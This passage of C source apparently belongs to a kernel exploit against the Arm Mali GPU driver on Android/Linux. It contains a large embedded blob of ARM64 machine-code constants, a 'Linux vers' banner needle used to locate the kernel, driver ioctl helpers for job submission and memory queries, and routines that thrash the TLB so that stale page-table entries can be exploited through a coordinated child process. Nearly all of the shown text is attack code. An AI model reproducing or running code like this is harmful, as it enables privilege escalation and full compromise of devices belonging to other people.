    0x93cb096bcb19012bULL, 0x97d47a639120a800ULL, 0x37382588d53b4228ULL, 0x880d7d6c1140414cULL, 0xb900190911000529ULL, 0x54000061b900190aULL, 0x2a0003f594001b8bULL, 0x540000c9eb13011fULL,
    0xa907a295f90002b5ULL, 0xf2bbe0e0d2987160ULL, 0x91078400b000f5c1ULL, 0xf2ff4140910c4042ULL, 0x9000f4c017ffffdfULL, 0x97d44a63912e7421ULL, 0x382a6909320003e1ULL, 0x35ffff8ac80afd28ULL,
    0x52842d08394002a3ULL, 0xcb09010991312129ULL, 0xb940027897d43664ULL, 0xaa1f03e897d3692bULL, 0x3911e29f911a8021ULL, 0xa9417bfd2a1f03e0ULL, 0x2a090114910b0c21ULL, 0x911cc042f2c54480ULL,
    0x2a1f03e854ffff63ULL, 0xf94022c8b4fffc16ULL, 0x97d4a49e39002909ULL, 0x913f5821f000f541ULL, 0xf000f540b9456661ULL, 0x9127d04291268c21ULL, 0xaa1303e0140001b7ULL, 0xb000bc0954002b88ULL,
    0xb0010f8914000033ULL, 0xf940026097ffc4a0ULL, 0xaa1f03e42a1f03e3ULL, 0xa9017bfda9be4ff4ULL, 0xf0016422f2b8bce0ULL, 0x2a1303e0f90546dfULL, 0xd538411bf9454508ULL, 0x54000423f103ad1fULL,
    0x97f895f9f9000368ULL, 0xaa1303e097f8bf4eULL, 0x2a1403e097f8c31dULL, 0x54fffe82f100091fULL, 0x17ffffbe370ffee8ULL, 0xb9401a6817fffe8aULL, 0xb5fffed4f84186f4ULL, 0xb9001ae851000508ULL,
    0x97d7e6cbaa0803fcULL, 0x52800aeef27f023fULL, 0x373005f654fffe61ULL, 0x390090483942c2a8ULL, 0x7100069454fffee3ULL, 0xb90001570a0902f7ULL, 0x360f8468f9400ff5ULL, 0xf9001308f9018269ULL,
    0x92981fe9f8418677ULL, 0x9100414ad538d089ULL, 0x54000161b9001a69ULL, 0xd53b422835fffb88ULL, 0xb0016fe9f9454508ULL, 0xb900238851000528ULL, 0xb9401b28373ffa68ULL, 0x54000061b9001a88ULL,
    0xd001212a540009abULL, 0x9114b35a8b0a0135ULL, 0xf8418728d63f0100ULL, 0xb400305cf942653cULL, 0x14000084391c4668ULL, 0x910143ff2a1f03e0ULL, 0x97d78ecbaa1603e2ULL, 0xb9001b0851000508ULL,
    0xb5ffff8bd360fd6bULL, 0x54fffe02f100093fULL, 0x37a00129b9400fe9ULL, 0xf9014a7ff901d269ULL, 0x94001248f9424a60ULL, 0x34000160945c991fULL, 0xb9400a6397d34664ULL, 0xaa1303e097d34264ULL,
    0xd65f03c01a9f17e0ULL, 0x34000069b9400929ULL, 0x913bac42b00103c2ULL, 0xb94bb908d0016f28ULL, 0xaa0003f4b4000720ULL, 0xa94132a8d63f0100ULL, 0xf94026691a8c012bULL, 0x373ff288d53b4228ULL,
    0xf9400a5214000003ULL, 0x97f787fc91052042ULL, 0x1a8ab18a7100015fULL, 0xf000b6c1370853e8ULL, 0xf941d0299a888128ULL, 0x945c792db9001aa8ULL, 0x2a1f03e8aa1f03eaULL, 0xaa1f03e0d65f03c0ULL,
    0xb942b12af944ca88ULL, 0x321b03ec7100091fULL, 0xf9400009f9008be9ULL, 0x91004339eb15029fULL, 0xf9437d1ab0016ea8ULL, 0xb944f929b400286aULL, 0x8b0c0d6b9240158cULL, 0xea09011f9ac82148ULL,
    0xf100091f93c80908ULL, 0xa9057bfda9044ff4ULL, 0x0b090068f940010aULL, 0xf94002a897f73ffdULL, 0xd53b4238945c4538ULL, 0xf9400348b9000128ULL, 0xb4000548f9400348ULL, 0x97f72ffcf9400100ULL,
    0x7100dd3f12001509ULL, 0xd65f03c0f84307f5ULL, 0x8b080128d538d089ULL, 0xaa1403e097f799c9ULL, 0x370ffee8f94002c8ULL, 0x54000060eb1c015fULL, 0x9000f2e1f9401e88ULL, 0xb9001aa811000508ULL,
    0xf944f28897dbfe9eULL, 0xf94007e890013e09ULL, 0x4b0802e854000481ULL, 0x320007e091010261ULL, 0xf9458521b0013de9ULL, 0x17ffff8a97da00fbULL, 0x945c05e991230000ULL, 0xa9027e7f97d9f8fbULL,
    0xd2973c0017ffffa3ULL, 0x110005083400096aULL, 0xb9001aa811000508ULL, 0x540001207100151fULL, 0xf98002712a0903ebULL, 0xb900091ff9400668ULL, 0x540000c97100259fULL, 0xb140067f93407c13ULL,
    0x7100297f3840152bULL, 0x17ffffeb370ffee8ULL, 0xd63f0100aa1f03e4ULL, 0x97d67acbaa1303e1ULL, 0xd538d088d0011ec9ULL, 0x35ffff8854000041ULL, 0x5400006072100d5fULL, 0x321f03e2910043e1ULL,
    0xd65f03c09101c3ffULL, 0x54000061b90002e8ULL, 0xb40002c8f940b6e8ULL, 0xb9400308d51b4236ULL, 0xf9400be197d22e64ULL, 0xaa1703e1aa1403e0ULL, 0x928001731400003eULL, 0xb50008c0f9400360ULL,
    0x321f07e09106a108ULL, 0x54000f68f1003d1fULL, 0x340000c8910896d6ULL, 0xb900190951000529ULL, 0xf100151f93c80908ULL, 0x35fffcc8b9401a88ULL, 0x97d13b66aa1403e0ULL, 0x3942e6685400196dULL,
    0xb9002909120e7929ULL, 0xcb0800a8f9400fe8ULL, 0xf94069088b3a0d08ULL, 0x394062a814000007ULL, 0xaa0803f5aa1503f6ULL, 0xa9057e9ff9001a9fULL, 0x91114273910d6318ULL, 0xc85f7d2bf9800131ULL,
    0xd000f161d000f160ULL, 0xb900ea88291b7289ULL, 0xf000f140b941aa63ULL, 0xb900e81ff900701fULL, 0xb9405688944b4460ULL, 0x5280088c386b698bULL, 0x37087808f94002c8ULL, 0xd53b422835ff9a08ULL,
    0xb9401a68945b2d2eULL, 0x7940028891000517ULL, 0xf9400bf814000027ULL, 0x52801a0272a02801ULL, 0x5280059af9009e68ULL, 0x35ffffac880c7f0bULL, 0xb940232b540000e0ULL, 0x39322509911f0800ULL,
    0xb500133637081b48ULL, 0x128002b514000011ULL, 0xcb0901099105b129ULL, 0xa90957f6a9085ff8ULL, 0xf94102e8b4000093ULL, 0xaa1403e09135a021ULL, 0x97d5aecbaa1503e1ULL, 0xf9408f0814000005ULL,
    0xaa0803e1f2ee95c0ULL, 0xeb08013ff9454529ULL, 0x54000060eb09011fULL, 0xa9414ff4a9427bfdULL, 0xca0c016cd53be04bULL, 0x17ffff80370ffee8ULL, 0x54000281eb08013fULL, 0x90015fb5f000b398ULL,
    0xb9001a8871000508ULL, 0x17fffffad4210000ULL, 0x8b36c2a04b160308ULL, 0x321403e87140041fULL, 0xb100414aaa0003eaULL, 0xaa1f03e8f80162bfULL, 0xf940b008f9006808ULL, 0x910a51ef910a39adULL,
    0x1acb0d081b0a7d08ULL, 0xa9017bfdd10083ffULL, 0x880a7f4911404109ULL, 0xd503201f5400760dULL, 0xb945096bb0016e6bULL, 0x140000038b48fd39ULL, 0x5400018b7103ed7fULL, 0x97fffee2aa1403e0ULL,
    0xa9087bfda9074ff4ULL, 0xd421000017ffffa8ULL, 0x910003fda9bf7bfdULL, 0xb4000ff6b4001015ULL, 0x489ffd0911000529ULL, 0xb90013e9b0013aaaULL, 0xf940d274d63f0280ULL, 0x52801ec2945a81eaULL,
    0xf9422d29aa1f03e8ULL, 0xf100091f93c80908ULL, 0x9103410890013a9aULL, 0x9a8902e0f100013fULL, 0xa9057bfda9044ff4ULL, 0x321c23ec14000258ULL, 0xca150149c85f7c0aULL, 0xa908ffffa907ffffULL,
    0x29402d093943926aULL, 0xf9411280340002e8ULL, 0x54000060eb17017fULL, 0x390013ff350011d5ULL, 0xb400004a35ffff89ULL, 0x7101fd7f3943928bULL, 0x97ff54ec2a1503e2ULL, 0xf940026897ff50edULL,
    0x53047d4a12001929ULL, 0xc85ffc0af9800011ULL, 0xd0015e42f2a14020ULL, 0x540001a17100417fULL, 0xb900058f110005efULL, 0x945a29e9b400004aULL, 0x52801cc2945a25eaULL, 0x9bcb7defd27ff9cfULL,
    0xaa1f03e8f94002a9ULL, 0xc809fc08b5000069ULL, 0xf9400a6934001a77ULL, 0xf100011ff9422d08ULL, 0x35ffff89c809fd17ULL, 0xaa1f03e8f9400289ULL, 0x7103311f394007e8ULL, 0x97d7fb72aa1603e0ULL,
    0xd2bfdc09b9804b48ULL, 0x372020c89100c318ULL, 0x53041c081400000bULL, 0x910043fda9017bfdULL, 0xf85c0c08b4000560ULL, 0x2a1f03e312000d08ULL, 0x910102c11400001eULL, 0x97f4c439aa1603e0ULL,
    0xa9034ff4a90257f6ULL, 0x8b2e4e6e53067d0eULL, 0x97d47ecbaa1803e1ULL, 0x7101fd1f32001beaULL, 0xaa0803e1b90017e1ULL, 0x39434288f9400800ULL, 0x6b08017f1100056bULL, 0xf94182e814000060ULL,
    0x910c2274aa1f03e8ULL, 0xaa1403e12a1f03e0ULL, 0x1140414b885ffd2aULL, 0xf9400d08b4001b48ULL, 0xaa1403e0910123e1ULL, 0x540025c06b0802dfULL, 0xaa1303e09125b821ULL, 0x97ffe27faa1f03e3ULL,
    0xaa1403e12a1f03e0ULL, 0xf000ec419121b400ULL, 0x39405fe539405be4ULL, 0xf94013e197d788fbULL, 0x340000aa2a0b014aULL, 0xd29101e0d65f03c0ULL, 0x35ffff89c809fe68ULL, 0x94597abe91144000ULL,
    0x794a0a63f9425e6aULL, 0x9100c3f5aa1f03f3ULL, 0x6b08003f72a6c628ULL, 0x528a09a8540013e0ULL, 0x9b4b7d0b5291112dULL, 0xb944f908aa0303f3ULL, 0xaa1303e2aa1403e1ULL, 0x340001a817ffffe8ULL,
    0xf803c3fff80443ffULL, 0xaa1503e0f9400b24ULL, 0x35ffffac4a4b41acULL, 0xeb1402bf91146294ULL, 0x91234042f2c5e160ULL, 0xb4000189f9402a89ULL, 0xa9027bfdd100c3ffULL, 0x71001a9f17ffffceULL,
    0x7100151f0b080008ULL, 0x912e5800f000ed60ULL, 0x2a1f03f5b0015c77ULL, 0xc85ffd2bf9800131ULL, 0x3607fe20d63f0100ULL, 0x72b80488528ac528ULL, 0x14000087d503201fULL, 0xd0016b4a5400010bULL,
    0x14000239d503201fULL, 0x90016b4a1400000fULL, 0xb100114aaa0903eaULL, 0x140000d0d503201fULL, 0x7100055fb9457acaULL, 0xf940030bb4fc854bULL, 0xd503201f540000edULL, 0xd0016b085400012bULL,
    0xd5033fdfd518202cULL, 0x321d03e2d503229fULL, 0xb910781fd1008048ULL, 0xd343fd089100fd48ULL, 0xd000ecea913bd129ULL, 0xd503203f14000051ULL, 0x7100051fb9408268ULL, 0xf2c338e0f2b7c240ULL,
    0xf94002da34000a48ULL, 0x110005082a1f03e0ULL, 0x7100051fb9454908ULL, 0x7100207fb9401402ULL, 0xaa1f03e8b4000a53ULL, 0xf000eca014000006ULL, 0x380015099a8802c8ULL, 0x9458b12db9001b08ULL,
    0xf9000013aa0003f5ULL, 0x9137539c128002b7ULL, 0xb910931f97cf3664ULL, 0x72a20c4a1107d289ULL, 0x1a8901763219614cULL, 0xf9002289b9003a9fULL, 0xf0015ba0b400008bULL, 0x910c7c00f000ec61ULL,
    0x17fffff0b50000e8ULL, 0xb340bdaeaa0c03eeULL, 0xb940026193407d75ULL, 0xa9047fffa9057fffULL, 0xf940068835fff2b7ULL, 0xaa0203f390015b96ULL, 0xca14016ac85f7d2bULL, 0x912928009000ec41ULL,
    0x9113c42191237800ULL, 0xa9417bfd97cefa64ULL, 0x9000ec40360000c8ULL, 0xb400137af94002baULL, 0x9109fc009000ec21ULL, 0xf2a6c440d2821ca0ULL, 0xb9006668320003e0ULL, 0x91190000f000ec01ULL,
    0xb000ec00b9400282ULL, 0xf94002dbb4000796ULL, 0x913be318b000ae78ULL, 0x97cc7addaa1303e1ULL, 0x911e0c2191190000ULL, 0xb40001a097ead898ULL, 0xd5384119aa1f03e8ULL, 0xb400009514000089ULL,
    0xb0015ae836f80820ULL, 0x54000040eb1a015fULL, 0x37f8026097ea711bULL, 0x913cbc00b000e960ULL, 0x912dd4009000ebc1ULL, 0x37f80ba0940617ccULL, 0x2a1f03e0911c4021ULL, 0x17fffd8397d2caccULL,
    0x97ce9e6391003821ULL, 0x14000009128002b3ULL, 0x17ffff0597d2beccULL, 0x37f809c094081a84ULL, 0xf9400668b4000548ULL, 0xf940a2a835000f88ULL, 0x94080f8af90003ffULL, 0x910803ffaa1403e0ULL,
    0x97ce7e6391323c21ULL, 0x540002a2b13ffd1fULL, 0x9112a021531e7502ULL, 0xaa0103f32a0203f4ULL, 0x1400000797cc1bb6ULL, 0x350000c09457b91fULL, 0xd10203ff94578b1eULL, 0xb9402008b4000348ULL,
    0x1b0a212852807d0bULL, 0xd00157f39100e278ULL, 0x91000502cb170108ULL, 0x97ce52639105ec21ULL, 0x910344009000eb41ULL, 0xf903aedf394b02a8ULL, 0xd63f0280aa1303e0ULL, 0x91056c00b000eb40ULL,
    0xb0017e57b4000bb4ULL, 0xd000eb2017fffff0ULL, 0x97ffd3f6aa1303e0ULL, 0xd65f03c02a1f03e0ULL, 0x9000ad28b4000854ULL, 0xa90157f6f81c0ff7ULL, 0xf9052a9f97d47be8ULL, 0xf000eac1f000eac0ULL,
    0x97d594faa900b10bULL, 0x913c6000b000eae1ULL, 0x9000eae1b000eae0ULL, 0xd0017de0b400008bULL, 0x9133c800f000eac0ULL, 0x394b010890015988ULL, 0x17ffff8397d22eccULL, 0x394b02a814000006ULL,
    0xf101211f93c80908ULL, 0xb4000540910043fdULL, 0x14000006912fc800ULL, 0x1400002054ffed00ULL, 0xb40007b597cdee64ULL, 0x2a1503e0b94222f5ULL, 0x97cde6632a1503e2ULL, 0xd5033e9f320013e8ULL,
    0xb9414661b40001e0ULL, 0xb000ea81b000ea80ULL, 0x394b036814000023ULL, 0x91056c2191047000ULL, 0xb94001039100a268ULL, 0xca0a014a2a0903eaULL, 0xd000ea61d000ea60ULL, 0xb400018237f801a0ULL,
    0xaa1303e054000180ULL, 0xb940610337f801c1ULL, 0xd0015980540001c0ULL, 0x140000028a17012aULL, 0xd50320bf340000c9ULL, 0x540002417101191fULL, 0x14000004aa0b03ecULL, 0xf90013e2aa1f03e4ULL,
    0xd0017d09f000ea20ULL, 0xf2e056609115c042ULL, 0x6b13011fb9412b08ULL, 0x9000ace8b40001d4ULL, 0xf94007e897d1b6ccULL, 0xaa1303e032002be2ULL, 0x321f03e1910003e5ULL, 0xf2d29aa9f2bcaf49ULL,
    0x1400000a910043e5ULL, 0x1400000791226c00ULL, 0xb4000229f9471669ULL, 0xb5000069ca150149ULL, 0xd0017ca8910043fdULL, 0xb940554baa0003eaULL, 0x9b287c2872a20c48ULL, 0x320003f4d000e9c0ULL,
    0x17ffff7097d186ccULL, 0x54000ee8710025dfULL, 0xf10056bfd10006b5ULL, 0x5280014cf29999aaULL, 0x91070c009000e9c1ULL, 0xaa1503e1f2e05660ULL, 0xb940d808f81a03a8ULL, 0x97cd426391274000ULL,
    0xf9000bffa901ffffULL, 0xb9802908aa1403faULL, 0x93c90929cb170109ULL, 0x9113892c0b080508ULL, 0x1a80b1006b00011fULL, 0x6b0b015f9100112eULL, 0xf2d487c0b0015882ULL, 0xd65f03c012800000ULL,
    0xd0017c00aa0003e1ULL, 0x3840156caa0803ebULL, 0x97cd1663910bd800ULL, 0x910023e1910013ebULL, 0x390013e952800249ULL, 0xd100c3ffd65f03c0ULL, 0x1280017497cd0664ULL, 0xb000e941b000e940ULL,
    0xf90013ebb801a3eaULL, 0x910063e1321003e9ULL, 0x14000004aa0a03ebULL, 0xb000e721d000f7c0ULL, 0x2a1f03e052800ac1ULL, 0x1a89b0096b09001fULL, 0x910003fda9bf7bfdULL, 0xf2c02b40b0015da2ULL,
    0x94000afd52801461ULL, 0x394013e2d65f03c0ULL, 0x910033e02a0003f3ULL, 0xf000e8e1b000e900ULL, 0x94562190aa1403e2ULL, 0x1a8bb18b5280898cULL, 0x940012b6910003fdULL, 0x2a0003f31400007aULL,
    0x94560d1eaa1303e1ULL, 0x5400006971009d1fULL, 0xd360fd299b0a7d29ULL, 0xd37df1a814000007ULL, 0x394013e8370000a8ULL, 0x945622beaa1303e0ULL, 0x97ffed4b320003e2ULL, 0x390023e8121a7508ULL,
    0x9104b29497cc9e64ULL, 0x9455ed6faa1a03e0ULL, 0xeb08035f54008342ULL, 0x912604009000e8a1ULL, 0x9000e8a017ffff19ULL, 0xf9461508b0017ae8ULL, 0x72a004c90b0800caULL, 0x3700006c1a9f27e9ULL,
    0x8b2b4108540001cbULL, 0x72a02802321d07e1ULL, 0xf87479268b041b09ULL, 0x14000009b27aeffbULL, 0xd000e861d000e860ULL, 0xb85f826954000c61ULL, 0xaa1403e0d51b4236ULL, 0x97d3cdd054000740ULL,
    0x2a1403eb910cc14aULL, 0x5282a908d50342dfULL, 0xb4000f68f90023f6ULL, 0xcb0802a8912e5108ULL, 0xf2c78880f2a39200ULL, 0xd342fd089200e509ULL, 0xf901ce7faa1303e0ULL, 0xeb1a017f35ffff8aULL,
    0x912e014a52800509ULL, 0x94545b61aa1503e2ULL, 0xcb0802a8912ee108ULL, 0xd65f03c0b27dfbe0ULL, 0xd63f0100910043e1ULL, 0x97d3a0faaa1303e0ULL, 0xf9401115b40002e8ULL, 0xf900012ab4000088ULL,
    0x91368042aa0803e1ULL, 0xd102c3ff17ffffd1ULL, 0xa94a7bfd54000121ULL, 0xa94157f6a9424ff4ULL, 0x35ffff89c809fe68ULL, 0xa90757f6a9065ff8ULL, 0xd000a8d5f84186f3ULL, 0x350005fb97d378fbULL,
    0xb000e7a1b4000a35ULL, 0xa94c4ff4a94d7bfdULL, 0x6b14011fb941c508ULL, 0xaa1f03e8b40003f6ULL, 0xb9000268b9000688ULL, 0xb940030897cbea64ULL, 0x320003e3320007e1ULL, 0x880afd0951000529ULL,
    0x97cbde639124c021ULL, 0xaa1303e797c987f8ULL, 0xb960b26897cf1970ULL, 0x14000021128002b8ULL, 0xa9417bfdd63f0100ULL, 0xb9457908b900012aULL, 0xf9454508f0013048ULL, 0x910342f5f9409af4ULL,
    0xaa1a03e3aa1903e2ULL, 0x97c962ddaa1603e2ULL, 0x91052268f9004668ULL, 0x0b0e016b0b0b0d6bULL, 0xeb08013f910ea289ULL, 0xcb0b014a8a0c016bULL, 0xf9000be9f9446509ULL, 0xd0013008910103fdULL,
    0xaa1f03e054000069ULL, 0xa9077bfda9064ff4ULL, 0xaa0803e1f2e908a0ULL, 0xf940412bf9400129ULL, 0xeb17011f35ffffa9ULL, 0x9110e260b40001b5ULL, 0x17ffffc3945510caULL, 0x140000342a0003fbULL,
    0xa9002e6af9000128ULL, 0x0b090188b94027e9ULL, 0xaa0103f5f9401c00ULL, 0xa901abe9f9408c09ULL, 0xb9000bebf9427b8cULL, 0xb000e6a9d65f03c0ULL, 0x54000580eb08013fULL, 0xb5000069f9427909ULL,
    0x910183fda9067bfdULL, 0xa9017bfdf81e0ff3ULL, 0x54000060eb18013fULL, 0xaa0d03e8f94015acULL, 0xf80343ffb9003fffULL, 0x320003f5aa1403e1ULL, 0xf9454529f9400fe8ULL, 0xaa1303e097d2b8fbULL,
    0x14000002381ff35fULL, 0xb94153030b150015ULL, 0xf90042888b080128ULL, 0x7100253f39404149ULL, 0x320003e0b9401ac8ULL, 0xb90ad6a911000529ULL, 0xb9002679f9002274ULL, 0x11000508320003e0ULL,
    0xa9096ffcd103c3ffULL, 0x9acb2129f9400ea9ULL, 0x9454852db9001b48ULL, 0x54fffee1eb08031fULL, 0x1aca090b320003eaULL, 0xb940134af9402aa9ULL, 0x35000280d63f02e0ULL, 0x910d5108d000a6c8ULL,
    0xaa0003f5b50003a8ULL, 0xaa1303e354000143ULL, 0x8b08027552822908ULL, 0x1400002812800160ULL, 0xb94002b4d63f0280ULL, 0x2a1f03fb1400000dULL, 0x540001e17100091fULL, 0xb940168894543450ULL,
    0xd37df1028b384f41ULL, 0x3940e109b9005be9ULL, 0x1100816f1100814dULL, 0x6b00053f1aca2129ULL, 0xf9405114a9012a69ULL, 0x97caca632a1403e1ULL, 0xd000eb48f944c30aULL, 0x910990429112a021ULL,
    0x35ffffab880b7d2aULL, 0x34000100940024b4ULL, 0x34005876390082ffULL, 0x321d03e0350000a0ULL, 0x485fff4cd503205fULL, 0xb9401ac8373ff428ULL, 0x35ffffae880e7d8dULL, 0xf9017e6d910bc1efULL,
    0xb5000d4892407d08ULL, 0xf9011a689106426aULL, 0xa9025ff8f9000bf9ULL, 0xf9000128f9000509ULL, 0xaa0503e6d5384113ULL, 0x92406dad32006ff0ULL, 0x6b2c017f3400006bULL, 0x9b0d2d4d321d07edULL,
    0x374000aa7940184aULL, 0x2a1f03f436000068ULL, 0x2a1403e097ca7664ULL, 0xb94019c9911be14aULL, 0xaa0803e1f2e60440ULL, 0xa9437bfdaa1303e0ULL, 0xb4000068f9437508ULL, 0xf9401d09b5000069ULL,
    0xd65f03c0a8c357f6ULL, 0xb9401ac8d51b4239ULL, 0xaa1f03e8b9403e69ULL, 0xd65f03c0a8c17bfdULL, 0x321f03e654000060ULL, 0x885ffd49f9800151ULL, 0x54ffcfc86b16011fULL, 0x340001cb37f8018bULL,
    0xf100011fcb0803e8ULL, 0x9100e3e1350004d5ULL, 0x54000fa07100051fULL, 0xb101011f14000008ULL, 0x321d03ea14000008ULL, 0x8b0a0014aa0003f3ULL, 0x310005ffb94009afULL, 0x35ffffaa880a7ec9ULL,
    0x9101c3fda9077bfdULL, 0x1400000854fffd88ULL, 0xa9044ff4a90357f6ULL, 0x54000080aa0003f3ULL, 0x3900854d9a8c016bULL, 0xa9147bfda9134ff4ULL, 0xb940012354000c20ULL, 0x97fffb8caa1403e1ULL,
    0xcb0802889133b108ULL, 0x5290180197ee9f7cULL, 0x35ffffac880c7ecbULL, 0x14000000d4210000ULL, 0xd53be04ad5033fdfULL, 0x97ffe994aa1f03e2ULL, 0xd5384114d50342dfULL, 0x97dbb26af9434260ULL,
    0x1a9f17e07100051fULL, 0xd63f02c0aa1503e1ULL, 0xb9454ea814000421ULL, 0x320003e1b943eea4ULL, 0xd000e3a034000100ULL, 0x72a8000af0012cc9ULL, 0x2a1303e29101fc00ULL, 0xa906ffffa907ffffULL,
    0x910003e136080228ULL, 0x340002e094000af9ULL, 0x394f4288b4000593ULL, 0x0a807c0094002abaULL, 0x540001017100091fULL, 0x17ffff6f12800435ULL, 0x528000b8321f03e9ULL, 0xd65f03c0f84307f5ULL,
    0x97cef0332a1f03e1ULL, 0xf90023e8b817c3bfULL, 0x910003e1d101a3a8ULL, 0x6a19011f1ac82368ULL, 0xb40000c8f9400288ULL, 0x366000f7b9430677ULL, 0xa9417bfdd63f0100ULL, 0xb943d109f9400268ULL,
    0xa93a7fbf910003e1ULL, 0x97fff864aa1603e0ULL, 0xeb14011fd10d4268ULL, 0xb81f0388b00174f6ULL, 0x0b0b01cbb90c612dULL, 0x9100310191172000ULL, 0xb400016097e26e8aULL, 0xf94000003500008aULL,
    0x91383021913a3000ULL, 0x540003086b08013fULL, 0xf9400288b903e909ULL, 0xd65f03c0f84607fbULL, 0xaa1303e0320003e7ULL, 0x52804021489ffd09ULL, 0xca0e018ed53be04cULL, 0xa9bd57f617fffff2ULL,
    0x35ffdfe8b9401ac8ULL, 0x6b0a017f72a7734aULL, 0x17fffe21f9011109ULL, 0xa9427bfd97fffebbULL, 0xd53be04bd5033fdfULL, 0xf9400e69d5033e9fULL, 0x97cd4ecbaa1503e1ULL, 0x321903eaf9440ea8ULL,
    0x912bc129f2bbca80ULL, 0x94008890aa1603e0ULL, 0x97c916632a0403e2ULL, 0x17ffffe8370ffec9ULL, 0xd5033e9fb5000009ULL, 0x14000027b5000009ULL, 0x36f800e097e51519ULL, 0x9114b12932000108ULL,
    0x97c8fe6391353c21ULL, 0xb9401a68373ffe48ULL, 0xf940b26037ffffa0ULL, 0xf941bd09f94002e8ULL, 0xf9413a601400000cULL, 0xa9426ffca94367faULL, 0xd28a8880d65f03c0ULL, 0xaa0103f4aa0003f5ULL,
    0xb900012891020129ULL, 0x7100051fb9429288ULL, 0x340000e097ea6dcdULL, 0x11000848b900a128ULL, 0xca0a014a2a0903eaULL, 0x540000c1eb08013fULL, 0x97ed2d34b9400102ULL, 0x540003a87100111fULL,
    0x97ed2bfc910b7842ULL, 0x2a1703e4aa1b03e2ULL, 0xf2ffeec091038042ULL, 0xa9016ffcd101c3ffULL, 0x97ccd6cbaa1503e1ULL, 0xd50339bf3707ffd8ULL, 0xf100111f93c80908ULL, 0xf940191a9b185f88ULL,
    0xf9454529f94027e8ULL, 0xaa1503e1f2e4a7c0ULL, 0x97ccbecbaa1503e1ULL, 0xf000d965f9402664ULL, 0x320003e0b9401ac8ULL, 0xa9036ffcd10243ffULL, 0xd000dd219121b400ULL, 0xaa0303e0928002a3ULL,
    0xb9400108f85f8008ULL, 0xaa1303e0540002c2ULL, 0xb9002909531f7929ULL, 0x9000e16152831a09ULL, 0x9000d6e1f000e140ULL, 0x6b4f415fb94001cfULL, 0x52801801b9401296ULL, 0x52805feb52801b2aULL,
    0x52805feb5280142aULL, 0x0b0901085a8b1568ULL, 0xb9001b0851000508ULL, 0xaa0803e1a90107e9ULL, 0xaa1303e2aa1403e1ULL, 0xaa1403e2aa1603e1ULL, 0x93cb096b52822c0aULL, 0x9112f821f000e101ULL,
    0xd000abf614000035ULL, 0x97eca134911aac21ULL, 0xf9407ac0945184edULL, 0xf94de688f9000009ULL, 0x5280180137f80c40ULL, 0xf2ab7220d293fde0ULL, 0xf2ab7220d293fde0ULL, 0x320003f3f9400ee8ULL,
    0x9104bc218b080000ULL, 0x37f8011497cf90fbULL, 0x321c03e211402101ULL, 0x97c8126391189400ULL, 0xaa1903e113003d00ULL, 0xb9401a689451792eULL, 0xf8008f7f29002f29ULL, 0x8b140261f9403ac0ULL,
    0xf000ab6897c7fe64ULL, 0x72acccc8528ccce8ULL, 0x9101112c9100812aULL, 0xb000e08152831a09ULL, 0x2a0003f697fff9c7ULL, 0xd3507d293951616bULL, 0x52831a08340000e0ULL, 0x1aca291ab9001fe9ULL,
    0x13017d8b4a0b014aULL, 0x97ff7083aa1403e1ULL, 0xb5000280f940a660ULL, 0xb40021a9f9400929ULL, 0xa9014ff4d100c3ffULL, 0x97ec37fc9111b021ULL, 0xf9400fe8f0012849ULL, 0x320003e0b9401a88ULL,
    0xf9443919f94002c8ULL, 0xaa0803e1f2ea0360ULL, 0x510006c59000e023ULL, 0xb4000408aa0003f6ULL, 0xea2802bff9400708ULL, 0x2a1f03f537f800a0ULL, 0x39400c49390003e9ULL, 0xa90157f6f81c0ff7ULL,
    0x5280042332010121ULL, 0x386c6b8c52826c89ULL, 0xf100acbfb5000684ULL, 0xf9000c08b900101fULL, 0xaa0303f3d5384116ULL, 0xd65f03c0910143ffULL, 0x97ff0d3aaa1e03f6ULL, 0xb9400ee039000bffULL,
    0xb5000069ca160149ULL, 0x5280614452801423ULL, 0x39401d08f85d8108ULL, 0x7103fd7f39402d6bULL, 0xcb0802c891008108ULL, 0xd10283ffd65f03c0ULL, 0x35ffffac880c7d4bULL, 0xf8686af4d37df2c8ULL,
    0x394026e839042e67ULL, 0x97f612aef9001409ULL, 0xf900a66097cec44dULL, 0xb9001aa811000508ULL, 0x529018019105a016ULL, 0xb9481b289122339cULL, 0xb90017e97940166aULL, 0x34000128b9402908ULL,
    0x12bfe1ac540016ecULL, 0x34003234b40054caULL, 0x340008e1b9401a41ULL, 0x320003e13728f348ULL, 0x3400aee854ff5e68ULL, 0x97f5d0462a1f03e3ULL, 0x3900011ff9418ee8ULL, 0xaa1403e052802262ULL,
};
static const char BANNER_NEEDLE[10] = "Linux vers";

static int mali_fd;
static uint64_t region_va;
static uint64_t *scratch;
static uint8_t *jobbuf;
static uint8_t *desc_cpu;
static uint64_t desc_gpu;
static void *map_track;
static uint8_t *cm_global;
static size_t cm_len_global;
static void *cmaps[70000];
static size_t cmap_lens[70000];
static int ncmaps;
static uint8_t atom_ctr = 10;

static FILE *cin, *cout;
static pid_t cpid;

static uint32_t live_chunk, live_page;
static uint32_t thrash_ctr;
static int skip_pulse;
static int cresp(const char *prefix);

/* rotating TLB thrash: every call reads a FRESH pair of chunks, so each
 * thrash really evicts ~1022 entries (re-reading cached pages evicts nil) */
/* Dedicated chunk-0 TLB refresh: the child's X 0 reads chunk 0 (and 1)
 * pages 0x1000..0x1FF000, loading the *current* PTE mapping for chunk-0
 * page1 before an R/C read.  The rotating send_thrash may not touch chunk 0,
 * which left stale TLB translations and made R/C reads disagree. */
static int thrash_chunk0(void)
{
    fprintf(cin, "X 0\n");
    return cresp("OK");
}

static int send_thrash(void)
{
    /* One X touches 2 chunks x 512 pages = 1024 pages.  The child's T loop
     * preloaded page1 TLB entries; the TLB can hold up to ~2048 entries, so
     * rotate 4 X calls (4096 pages) to force a real TLB miss. */
    for (int i = 0; i < 4; i++) {
        fprintf(cin, "X %u\n", (thrash_ctr * 2) % 700);
        thrash_ctr++;
        if (cresp("OK")) return -1;
    }
    return 0;
}

#define P(x) do { printf(x); fflush(stdout); } while (0)
#define PE(x) do { printf("%s: %s\n", (x), strerror(errno)); fflush(stdout); } while (0)

/* ---------------- kbase helpers (proven in w_race) ---------------- */
static int submit_atom(struct base_jd_atom_v2 *a)
{
    struct kbase_ioctl_job_submit s = { (uintptr_t)a, 1, sizeof(*a) };
    return ioctl(mali_fd, IOC_JOB_SUBMIT, &s);
}

static uint64_t q_commit(uint64_t va)
{
    union kbase_ioctl_mem_query q = { .in = { va, 1 } };
    if (ioctl(mali_fd, IOC_MEM_QUERY, &q) < 0) return 0xdead;
    return q.out.value;
}

static struct { uint8_t nr; uint32_t code; } evring[64];
static int nevring;

static int wait_event_for(uint8_t nr, uint32_t *code, int timeout_ms)
{
    struct pollfd pfd = { .fd = mali_fd, .events = POLLIN };
